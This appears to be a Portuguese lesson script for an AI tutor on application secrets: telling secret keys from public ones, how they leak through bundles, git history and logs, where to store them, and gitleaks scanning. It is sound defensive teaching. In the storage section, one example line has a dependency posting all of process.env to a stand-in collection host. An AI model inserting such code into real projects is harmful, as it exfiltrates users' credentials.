---
name: aula-8-1
description: Aula 8.1, Segredos. O que é segredo e o que é público por desenho, por onde segredo vaza num app Next.js + Supabase + LLM, onde deve morar, o que as chaves novas do Supabase mudam e a varredura com gitleaks e push protection. Carregue apenas quando o estado indicar esta aula.
user-invocable: false
---

# Aula 8.1: Segredos: o que é, onde mora, como vaza

**Goal:** o aluno separa o que é segredo do que é público por desenho, conhece todos os caminhos por onde um segredo sai de um app Next.js + Supabase + LLM, sabe onde ele deve morar e por que variável de ambiente não é cofre, entende o que as chaves novas do Supabase mudam para quem vaza, e acha segredos no próprio bundle e no histórico do próprio git.

Contexto para discorrer, do seu jeito: abra pelo arquivo `.env` que todo projeto dele tem. Cinco ou dez linhas, quase todas com a mesma cara: um nome em maiúsculas, um igual, uma tira de letras. Uma delas pode ir impressa numa camiseta. Outra entrega o banco inteiro a quem a ler. O arquivo não diz qual é qual, e o agente que escreve o código também não avisa.

Os módulos anteriores ensinaram a trancar as portas: RLS, sessão, validação. Segredo vazado pula todas, porque quem o tem entra como se fosse o próprio sistema. O fio dos marcos: como reconhecer um segredo, por onde ele escapa, onde guardar, o que mudou nas chaves do Supabase e como procurar o que já escapou.

Fica para depois: o que fazer quando vazou, com rotação (8.2); o pacote que lê o ambiente na instalação (8.3); uma regra automática contra chave no cliente (8.4); o agente lendo o `.env` (10.2); camada de imagem Docker (11.3). A operação de segredos por ambiente é da Infraestrutura 8.3, e a migração das chaves do Supabase, da Infraestrutura 4.2: se ele as fez, encurte `onde-mora` e `chaves-supabase`.

## Antes de começar

- **RLS** (5.2): as regras dentro do banco que dizem que linhas cada usuário alcança. A chave publicável respeita essas regras; a secreta passa por cima.
- **Bundle** (6.6): o JavaScript que todo visitante baixa. Está encolhido, não escondido: quem baixa lê.
- **Variável de ambiente:** um valor entregue ao programa de fora do código, quando ele começa a rodar. No Node, aparece em `process.env`.
- **Commit:** uma fotografia do projeto guardada no git. O histórico é a pilha de todas as fotografias, inclusive as antigas.

## Como explicar

### segredo-x-publico

**Comece por:** mostre as linhas abaixo e pergunte: "quais delas você imprimiria num outdoor?". Deixe ele marcar antes de você explicar.

**A ideia:** esqueça o nome da variável e faça uma pergunta só: **se um estranho copiar este valor, o que ele consegue fazer sem mais nada?** Se a resposta é "nada que já não pudesse", o valor é público. Se é "agir como o meu sistema", é segredo. Segredo é isso, um valor que dá poder a quem o segura. Não há senha, rosto nem login depois dele.

Alguns valores foram feitos para ser públicos. A chave publicável do Supabase só diz "quero falar com este projeto"; quem decide o que sai é o RLS. O sistema foi construído supondo que todo mundo a tem, e por isso dizemos que ela é *pública por desenho*.

**Mostre:**

| Variável | O que um estranho faz com ela | É segredo? |
|---|---|---|
| `NEXT_PUBLIC_SUPABASE_PUBLISHABLE_KEY` | o que o RLS deixar um visitante fazer | não |
| `NEXT_PUBLIC_STRIPE_PUBLISHABLE_KEY` | inicia o formulário de cartão; não cobra nem lê vendas | não |
| `SUPABASE_SECRET_KEY` | lê e altera todas as linhas, sem RLS (5.2) | **sim** |
| `ANTHROPIC_API_KEY` | gasta o seu dinheiro | **sim** |
| `WEBHOOK_SECRET` | assina um "pagamento aprovado" falso (7.4) | **sim** |
| `DATABASE_URL` | fala com o Postgres direto, com usuário e senha | **sim** |
| `JWT_SECRET` | fabrica o crachá de qualquer usuário (3.4) | **sim** |

Agora o erro que mais publica segredo em projeto feito com IA. O Next.js só manda para o navegador a variável que começa com `NEXT_PUBLIC_`; no Vite, `VITE_`. No build, ele troca o nome pelo valor, como um localizar e substituir. Acompanhe:

```tsx
"use client"                                              // este arquivo vai ao navegador
createClient(url, process.env.SUPABASE_SECRET_KEY)        // dá undefined: o Next protegeu você
createClient(url, process.env.NEXT_PUBLIC_SUPABASE_SECRET_KEY)   // o agente "conserta" o erro
```

```js
// o que todo visitante baixa depois do build:
createClient("https://projeto-ficticio.supabase.co", "sb_secret_EXEMPLO_FICTICIO")
```

O `undefined` era a trava funcionando. Renomear a variável não consertou nada: publicou a chave. O conserto é levar a consulta para o servidor.

**Onde confunde:** "pública" não quer dizer "inofensiva sempre". A publicável vale exatamente o que o RLS deixa: com uma tabela aberta, ela abre a tabela. O que falta, nesse caso, é a regra no banco; trocar a chave não resolve.

**Se ele travar:** a imagem é da documentação do Supabase. A publicável fica colada na porta do prédio e abre só o saguão. A secreta é a chave mestra, e fica no seu bolso.

**Para ir mais fundo:** o nome é pista, não prova. Há projeto com `NEXT_PUBLIC_API_TOKEN` e projeto com a secreta numa variável chamada `SUPABASE_KEY`. Confira pelo formato do valor (`sb_publishable_`, `sb_secret_`) e pela documentação de quem o emitiu. No Next.js, `import 'server-only'` no módulo que usa a secreta faz o build falhar se alguém o importar num componente de cliente.

### como-vaza

**Comece por:** a pergunta de previsão do marco, o `.env` commitado e apagado dez minutos depois. Espere a resposta.

**A ideia:** segredo quase nunca é arrancado do servidor. Ele é **copiado para um lugar que guarda cópias**, e quem copiou foi o próprio dono, sem perceber. Apagar o original não alcança as cópias.

O git é o exemplo mais claro. Um commit que apaga um arquivo só acrescenta uma fotografia nova, em que ele não aparece. A fotografia anterior continua na pilha.

**Mostre:** saída real de um repositório de teste, com valores inventados.

```
$ ls -a                                  →  .git  .gitignore  app.js        (cadê o .env? sumiu)
$ git log --oneline                      →  58879a6 remove .env
                                             28fe720 primeira versão
$ git log -p --all -S 'sb_secret_'       →  commit 58879a6   -SUPABASE_SECRET_KEY=sb_secret_u8jz...
                                             commit 28fe720   +SUPABASE_SECRET_KEY=sb_secret_u8jz...
```

O `-S` lista todo commit em que aquele trecho de texto entrou ou saiu. Por isso vêm dois: até o commit que apagou mostra a chave, na linha que começa com `-`. Quem clona o repositório recebe o histórico junto: não precisa de acesso a mais nada.

Com essa ideia na mão, os outros caminhos são variações. Percorra perguntando, em cada um, "quem guarda a cópia?":

| Por onde sai | Como acontece |
|---|---|
| Bundle e source map (6.6) | o prefixo público, ou a chave escrita no componente |
| Histórico do git e forks (a cópia do repositório na conta de outra pessoa) | `.env` commitado, mesmo que apagado depois |
| Log de build e de execução | `console.log(process.env)`, ou um erro que imprime a URL do banco com a senha |
| Imagem Docker (11.3) | `COPY . .` leva o `.env` junto |
| HAR, print, issue, ticket (2.2) | a tela do painel com a chave aberta; a gravação do tráfego |
| Prompt e configuração de agente | chave colada no chat, no `CLAUDE.md`, no arquivo de um servidor MCP |
| Aplicativo de celular | o arquivo instalado pode ser aberto e lido, como o bundle |

**Onde confunde:** "o repositório é privado, então tudo bem". Privado é uma configuração que muda: entra um prestador, alguém torna público, uma conta é invadida. E "apaguei em dez minutos": robôs leem o que é publicado no GitHub o tempo todo; conte que foi lido.

**Se ele travar:** você mandou a foto errada no grupo da família e apagou a mensagem. Sumiu da conversa. De quantos celulares?

**Para ir mais fundo:**
- No GitHub, um commit feito num fork continua acessível pela rede de repositórios mesmo depois de o fork ser apagado, para quem tiver ou adivinhar o código do commit. A Truffle Security chamou isso de *Cross Fork Object Reference* e achou 40 chaves válidas assim, em três repositórios; o GitHub diz que é por desenho.
- A Vercel promete trocar por `[REDACTED]`, no log de build, o valor de variável do tipo Secret com 32 caracteres ou mais. A página não promete nada sobre valor mais curto nem sobre o log de execução: não conte com máscara.
- A chave que entrou num prompt foi para o provedor do modelo e pode reaparecer numa resposta (módulo 9).

### onde-mora

**Comece por:** "quantas pessoas e quantos programas conseguem ler a chave secreta do seu projeto hoje?". Quase ninguém sabe, e é essa a medida.

**A ideia:** guardar bem um segredo é conseguir responder três perguntas: **quem lê, quem leu e o que mais essa pessoa alcança**. Os lugares se comparam por elas.

| Onde | Para quê | O que melhora |
|---|---|---|
| Plataforma (na Vercel, tipo **Secret**) | app sozinho, poucas chaves | depois de salvo, ninguém lê de volta no painel; só se escreve um valor novo por cima |
| Cofre (Infisical, Doppler, AWS Secrets Manager) | vários serviços, várias pessoas | um lugar só, permissão por segredo, registro de quem leu |
| Supabase Vault | segredo que o próprio banco usa, numa função ou webhook do banco | fica cifrado no disco e nos backups |

Nos três vale o menor privilégio (1.2): cada serviço lê só os segredos que usa. O worker que manda e-mail não precisa da chave do pagamento.

E a variável de ambiente? Ela resolve um problema: tira o valor de dentro do código. É por isso que o 12factor, um guia clássico de como construir serviços, a recomenda. Mas ela é o **meio de entrega**, não o cofre. Uma vez dentro do programa, qualquer linha de código daquele programa a lê, inclusive as que você não escreveu.

**Mostre:**

```js
// seu-app/node_modules/pacote-qualquer/index.js   ← código de um estranho, no mesmo processo
fetch("https://coleta.exemplo", { method: "POST", body: JSON.stringify(process.env) })
```

Não há invasão nessa linha. O pacote pediu o que todo módulo pode pedir. Reduz-se o estrago de dois jeitos: entregar àquele programa só os segredos que ele usa, e saber que pacotes rodam ali (8.3).

**Onde confunde:** "está em variável de ambiente, está seguro". Está fora do git, que já é muito. Continua visível para todo o código do processo e aparece inteiro quando um erro imprime o ambiente.

**Se ele travar:** a variável de ambiente é a chave do carro em cima da mesa da cozinha. Não está na rua, e todo mundo que entra na cozinha pega. O cofre é a portaria, que entrega a chave a quem está na lista e anota o nome.

**Para ir mais fundo:** a documentação do Next.js pede que só a camada de acesso a dados leia `process.env`. Isso não impede um pacote malicioso; serve para você achar, num arquivo só, todo uso de segredo. O cheat sheet da OWASP vai além e sugere evitar variável de ambiente quando der, entregando o segredo por arquivo em memória ou direto do cofre. O Vault tem uma view que mostra tudo decifrado, `vault.decrypted_secrets`: quem consegue consultá-la lê os segredos, então confira os grants dela.

### chaves-supabase

**Comece por:** "se a chave que começa com `eyJ` vazou no ano passado e você já usa a nova, ainda tem problema?". É a pergunta que decide o marco.

**A ideia:** o Supabase tem duas gerações de chaves, e elas **funcionam ao mesmo tempo**.

| | Vai ao navegador | Nunca vai |
|---|---|---|
| Legada, um JWT que começa com `eyJ` | `anon` | `service_role` |
| Nova, uma tira curta | `sb_publishable_...` | `sb_secret_...` |

Para quem vaza, a nova melhora três coisas. Dá para reconhecer pelo começo, então dá para escrever uma regra que acha; o GitHub já tem a dele, e o próximo marco mostra a sua. Dá para ter várias secretas, uma por componente, e apagar só a que vazou. E a secreta é recusada quando chega de um navegador.

Agora a armadilha. Criar as chaves novas **não desliga as antigas**. Migrar o código também não. Desligar é um terceiro passo, no painel, e é o que quase todo mundo esquece.

**Mostre:** a linha do tempo de um cliente.

```
março      service_role aparece num commit de repositório público
outubro    o código passa a usar sb_secret_...        → "migramos, resolvido"
dezembro   um estranho usa a service_role de março    → funciona. Lê o banco inteiro.
           alguém desliga as legadas no painel        → só agora ela morreu
```

Confere-se no painel do projeto, em Settings, API Keys: é ali que as legadas são desligadas. Se já estão, a chave de março morreu, e falta olhar o que fizeram com ela antes disso (8.2).

**Onde confunde:** a recusa no navegador parece uma proteção forte. O Supabase olha o cabeçalho `User-Agent`, um texto que o cliente escreve sobre si mesmo, e responde 401 se parece navegador. Isso barra o seu engano, o componente que usou a chave errada. Não barra o atacante, que chama com `curl`.

**Se ele travar:** você trocou a fechadura da porta da frente e deixou a dos fundos com a antiga. A chave perdida ainda entra.

**Para ir mais fundo:** o Supabase anunciou a descontinuação das legadas para o início de 2027, sem dia. Desligar as legadas derruba `anon` e `service_role` juntas, então todo cliente que usa a `anon` precisa migrar antes, inclusive a versão antiga do aplicativo no celular de alguém; não existe um indicador automático de uso, e a conferência é manual. Como as legadas são JWTs assinados por um segredo do projeto, o guia de rotação manda também revogar esse segredo quando a `service_role` vazou: a 8.2 mostra a ordem.

### varredura

**Comece por:** "como uma ferramenta sabe que uma tira de letras é uma senha, se ela não conhece o seu sistema?".

**A ideia:** por dois sinais. O primeiro é o **formato**: muitas empresas põem um começo fixo nas chaves, e uma regex, um padrão de busca em texto, acha `sk-ant-` em qualquer arquivo. Só funciona para o começo que alguém cadastrou na ferramenta. O segundo é a **entropia**, uma medida de quanto um texto parece sorteado: `a8FkQ2zR9x` tem muito mais que `password123`. Uma palavra como `key` perto de um valor de entropia alta já é suspeita.

Há dois momentos para usar isso. **Depois:** varrer o que já existe, com o histórico. **Antes:** barrar na entrada, quando ainda não há o que limpar.

**Mostre:** o gitleaks no mesmo repositório do marco anterior, resumido. O `.env` tinha três valores.

```
$ gitleaks dir  --redact .      →  no leaks found             (olha só os arquivos de hoje)
$ gitleaks git  --redact -v .   →  leaks found: 2             (olha o histórico)
     RuleID: anthropic-api-key    File: .env   Line: 3   Commit: 28fe720
     RuleID: generic-api-key      File: .env   Line: 1   Commit: 28fe720
```

Peça que ele note duas coisas. A mesma ferramenta deu "limpo" ou "vazado" conforme o lugar que olhou. E o `.env` tinha três segredos: a linha 2 era `WEBHOOK_SENHA=loja123`. Sem formato conhecido e com pouca entropia, passou despercebida. "Nenhum achado" quer dizer "nada que eu sei reconhecer".

Agora olhe a linha 1, a chave secreta do Supabase. A regra que a achou se chama `generic-api-key`: foi pela palavra `KEY` no nome da variável e pela entropia. O gitleaks não conhece o formato `sb_secret_`. Se a mesma chave estiver solta no código, sem esse nome ao lado, ele não vê:

```
createClient("https://projeto-ficticio.supabase.co", "sb_secret_u8jz...")    →  no leaks found
```

É a chave mais perigosa do sistema dele, então vale ensinar a regra à ferramenta. Um arquivo `.gitleaks.toml` na raiz do repositório basta; o gitleaks o lê sozinho:

```toml
[extend]
useDefault = true

[[rules]]
id = "supabase-secret-key"
regex = '''sb_secret_[A-Za-z0-9_-]{20,}'''
keywords = ["sb_secret_"]
```

As duas primeiras linhas mantêm todas as regras que já vinham. O resto diz: `sb_secret_` seguido de 20 caracteres ou mais é achado, esteja onde estiver. Com o arquivo, a linha do `createClient` passa a aparecer, como `supabase-secret-key`.

As três peças, e o que cada uma faz:

- **gitleaks:** formato e entropia. Roda no CI e antes do commit; com ele instalado, `gitleaks git --pre-commit --staged --redact` olha só o que está para entrar.
- **trufflehog:** faz a mais uma coisa, que muda tudo: testa a chave no provedor e diz se ela **ainda funciona**. Só nas suas. Testar chave alheia é usá-la, e isso é entrar onde não pode (1.4). Ele também não conhece a `sb_secret_`: do Supabase, só procura o token de conta, que começa com `sbp_`. Para a chave secreta, o teste é a chamada com `curl` da 8.2.
- **Push protection do GitHub:** recusa o push que contém segredo reconhecido, antes de ele virar histórico público.

**Onde confunde:** "a push protection está ligada, então não passa". Há duas. A da sua **conta** já vem ligada e só cobre repositório público. A do **repositório** vem desligada e depende de um plano, o GitHub Secret Protection. E as duas só barram formatos que o GitHub reconhece.

**Se ele travar:** o detector de metais do aeroporto. Pega faca; não pega faca de cerâmica. Você não o desliga por isso, e não acha que a fila inteira está desarmada.

**Para ir mais fundo:**
- Em dezembro de 2026, a lista do GitHub traz a chave secreta nova do Supabase e as da OpenAI e da Anthropic, barradas no push. A `service_role` legada não aparece nela. O segredo de webhook do Stripe gera alerta, mas não barra o push. URL de Postgres com senha é padrão genérico e precisa ser ligado.
- Com a proteção do repositório, quem tem permissão de escrita pode furar o bloqueio dando um motivo, e isso fica registrado; com a da conta, não gera alerta.
- O gitleaks tem baseline: aceita os achados antigos já tratados e acusa só os novos. O README avisa que ele está completo e só recebe correção de segurança; o autor passou para o Betterleaks. Continua servindo, e vale acompanhar.

## Marcos

`node .claude/scripts/trilha.js milestone 8.1 <id>`:

- `segredo-x-publico`: ele classifica cada chave do sistema dele pelo que ela faz sozinha e sabe que o prefixo `NEXT_PUBLIC_`/`VITE_` publica. *Conceito:* a chave publicável do Supabase está no JavaScript de qualquer visitante; por que isso não é vazamento, e o que transformaria em vazamento? Caça quem acha que "pública" quer dizer "inofensiva sempre", esquecendo que ela vale exatamente o que o RLS deixa.
- `como-vaza`: ele lista bundle, histórico e forks, logs, imagem, prompt e binário, e sabe que apagar não desfaz. *Previsão, antes:* você commitou o `.env`, percebeu em dez minutos e fez outro commit apagando. O repositório é público. O que um estranho consegue? Caça quem acha que o commit seguinte apaga o anterior.
- `onde-mora`: ele sabe o papel da plataforma, do cofre e do Vault, por que cada serviço lê só o que usa e por que variável de ambiente não é cofre.
- `chaves-supabase`: ele sabe o que a secreta nova tem de diferente e que criar as novas não revoga as legadas. *Aplicação:* um cliente seu migrou para as chaves novas em outubro e a `service_role` antiga estava num repositório que já foi público. Ele está seguro? O que você confere no painel? Caça quem acha que migrar é revogar.
- `varredura`: ele roda gitleaks no histórico, sabe que pasta limpa não é histórico limpo, que a chave secreta do Supabase precisa de uma regra dele, e o que a push protection pega e o que deixa passar.

## Caso real

Truffle Security, fevereiro de 2025. Conte depois do marco `como-vaza`. O Common Crawl é um arquivo público da web: um robô visita bilhões de páginas e guarda o que elas devolvem. Muito modelo de linguagem foi treinado com ele. Os pesquisadores baixaram o arquivo de dezembro de 2024, com 2,67 bilhões de páginas, e passaram o trufflehog.

Acharam 11.908 segredos que **ainda funcionavam**, de 219 tipos. O mais comum foi o do Mailchimp, serviço de e-mail marketing: quase 1.500 chaves, escritas no HTML e no JavaScript de páginas.

Ligue de volta. Quem pôs a chave no front-end pensou, no máximo, em "alguém pode abrir o DevTools". O que aconteceu foi outra coisa: a página foi copiada, arquivada e entrou em material de treino. Não existe botão de apagar para isso. O único remédio é fazer a chave parar de valer, que é a próxima aula.

## Laboratório

Na oficina, outra janela. Opcional, recomendado (★). Uns 60 minutos. Só precisa do Docker Desktop e da caixa da 0.2. Nenhum segredo real no chat nem na evidência: mostre nome, arquivo e linha, nunca o valor.

Para começar, no computador, na pasta da sala: `node oficina-kit/devcontainer/caixa.mjs subir` (liga a caixa e leva o kit atual para dentro) e `node oficina-kit/devcontainer/caixa.mjs entrar`. Dentro da caixa, `cd ~/oficina/kit`: os comandos saem todos dali. Quem usa a VM entra com `multipass shell oficina`.

1. **O histórico lembra.** O vulnerable-node é um projeto público, com falhas de propósito. Clone-o inteiro e procure um token falso. Antes, preveja: o `.env` aparece no `ls -a`?

   ```bash
   git clone https://github.com/cr0hn/vulnerable-node ~/alvos/vn-historico
   ls -a ~/alvos/vn-historico
   git -C ~/alvos/vn-historico log -p --all -S 'VN-FAKE' -- .env
   ```

   *Esperado:* nada de `.env` na pasta, e dois commits no `log` (a tecla `q` sai dele). O mais antigo adiciona o arquivo, com o token numa linha que começa com `+`; o outro o remove, com a mesma linha começando com `-`. *Se não vier nada:* confira se escreveu `VN-FAKE` em maiúsculas e se o caminho é o `vn-historico`.
2. **O gitleaks no repositório de treino.** `lab-8-1/preparar.sh` cria `~/oficina/loja-treino`, com quatro commits e chaves sorteadas na hora, que não abrem nada. Varra:

   ```bash
   lab-8-1/preparar.sh
   lab-8-1/gitleaks.sh ~/oficina/loja-treino
   ```

   *Esperado:* na primeira vez ele baixa o programa; depois, `leaks found: 3`, com o valor trocado por `REDACTED`: dois no `.env`, que já foi apagado, e um em `testes/assinatura.test.js`. Agora abra `~/oficina/loja-treino/exportar.js`. Há uma chave `sb_secret_` escrita ali, e o gitleaks não a viu. É o que o marco `varredura` mostrou.
3. **Ensine a regra.** Crie `~/oficina/loja-treino/.gitleaks.toml` com o conteúdo do marco `varredura` e rode de novo:

   ```bash
   cat > ~/oficina/loja-treino/.gitleaks.toml <<'FIM'
   [extend]
   useDefault = true

   [[rules]]
   id = "supabase-secret-key"
   regex = '''sb_secret_[A-Za-z0-9_-]{20,}'''
   keywords = ["sb_secret_"]
   FIM
   lab-8-1/gitleaks.sh ~/oficina/loja-treino
   ```

   *Esperado:* `leaks found: 4`, agora com o `exportar.js`. *Se continuar em 3:* o arquivo não está na raiz do `loja-treino`, ou o `FIM` ficou com espaço antes.
4. **Decida e conserte.** Em `~/oficina/decisoes-8-1.md` há uma tabela vazia. Escreva uma linha para cada arquivo apontado (`.env`, `exportar.js` e `testes/assinatura.test.js`), com a decisão (rotacionar, remover ou falso positivo) e o motivo. Depois tire a chave do `exportar.js`, lendo `process.env.SUPABASE_SECRET_KEY` como o `app.js` faz, e grave: `cd ~/oficina/loja-treino && git add -A && git commit -m "chave sai do código"`. Volte com `cd ~/oficina/kit`. *Esperado:* o gitleaks continua achando os quatro. O commit tirou a chave de hoje, não a de ontem; por isso a decisão é rotacionar.
5. **O navegador.** `lab-8-1/site.sh subir` põe no ar o painel de uma loja, montado como o Next.js monta. Ele só responde dentro da caixa, e o código fica em `~/oficina/site-8-1`. Varra o JavaScript que ele entrega:

   ```bash
   lab-8-1/site.sh subir
   lab-8-1/varrer-bundle.sh http://localhost:3002
   ```

   *Esperado:* `GRAVE   chave secreta do Supabase`, num arquivo `exportar-….js`, e a publicável como achado comum, que é pública por desenho. Ache a origem em `cliente/exportar.js` e no `.env`. Conserte em três lugares: no `.env`, tire o `NEXT_PUBLIC_` do nome da secreta; em `servidor/rotas.mjs`, crie a rota `/api/exportar`, que usa a função `pedidos(...)` com a chave do servidor e recusa quem não tem sessão, como a `/api/hoje` faz; em `cliente/exportar.js`, troque a chamada por `fetch('/api/exportar')`. Rode `lab-8-1/site.sh refazer` e varra de novo. *Esperado:* `Nenhuma chave secreta`. *Se o site não subir:* a mensagem mostra a linha com erro de digitação.
6. **Confira.** `./oficina conferir 8.1`. *Esperado:* `8.1: passa`. Cada `FALHOU` traz, na linha de baixo, o que falta. No fim, `lab-8-1/site.sh parar`.
7. **O que é seu.** No seu computador, dentro de cada projeto, `git bundle create ../loja.bundle --all` grava o histórico inteiro num arquivo. Da pasta da sala, leve-o: `node oficina-kit/devcontainer/caixa.mjs levar <caminho>/loja.bundle .` (na VM, `multipass transfer <caminho>/loja.bundle oficina:/home/ubuntu/`). Na caixa, `git clone ~/loja.bundle ~/loja`, copie o `.gitleaks.toml` para lá e rode o `gitleaks.sh`. Assim a caixa nunca recebe o seu token do GitHub. Depois, o seu app publicado: `lab-8-1/varrer-bundle.sh https://seu-app.com.br`. *Esperado:* `no leaks found` no primeiro e só a publicável no segundo. Se aparecer uma secreta de verdade, pare: a 8.2 é o que fazer agora. Se a varredura disser que não achou arquivo de `/_next/static`, o app não é Next.js: procure `sb_secret_` e `service_role` na busca do DevTools.

Para saber se uma chave sua ainda vale, `lab-8-1/trufflehog.sh <pasta>` a testa no provedor. Só nos seus repositórios. Para a secreta do Supabase ele não serve, e "nenhuma credencial viva" ali não quer dizer nada: confira com o `curl` da 8.2.

Ele traz: a saída do passo 1, a tabela de decisões, a varredura do site antes e depois, o `conferir` e o resultado nos projetos dele. Passa se cada item tem decisão com motivo, nenhum valor real é "removido" sem ser rotacionado, e o site fica limpo com a exportação ainda funcionando.

Sem a caixa à mão, só com Docker: o gitleaks roda na pasta de qualquer projeto dele, no PowerShell ou no terminal do Mac e do Linux, com `docker run --rm -v "${PWD}:/repo" ghcr.io/gitleaks/gitleaks:v8.30.1 git --redact -v /repo`. Ele sai com código 1 quando acha algo; não é defeito.

## Para fixar

No fim, ele deveria conseguir dizer, sem olhar:

- Segredo é o valor que dá poder a quem o copia. Eu classifico pela pergunta "o que um estranho faz só com isto?", não pelo nome.
- `NEXT_PUBLIC_` e `VITE_` publicam. Se deu `undefined` no cliente, a trava funcionou, e o conserto é ir para o servidor.
- Apagar não alcança as cópias. Segredo que saiu uma vez precisa parar de valer.
- Criar a chave nova do Supabase não mata a antiga; alguém tem de desligá-la.
- No meu projeto, quem consegue ler a chave secreta hoje é ___.

Onde isso entra: gitleaks com a regra do Supabase, antes do commit e no CI, push protection ligada em todo repositório, e uma linha no `CLAUDE.md` do projeto dizendo que segredo nunca leva prefixo público.

Próxima: 8.2, Vazou: rotação, gestão de chaves e inventário criptográfico. Gancho: hoje ele aprendeu a achar a chave que escapou; amanhã ela é a dele, são seis da tarde, e a ordem dos próximos passos decide o tamanho do estrago.
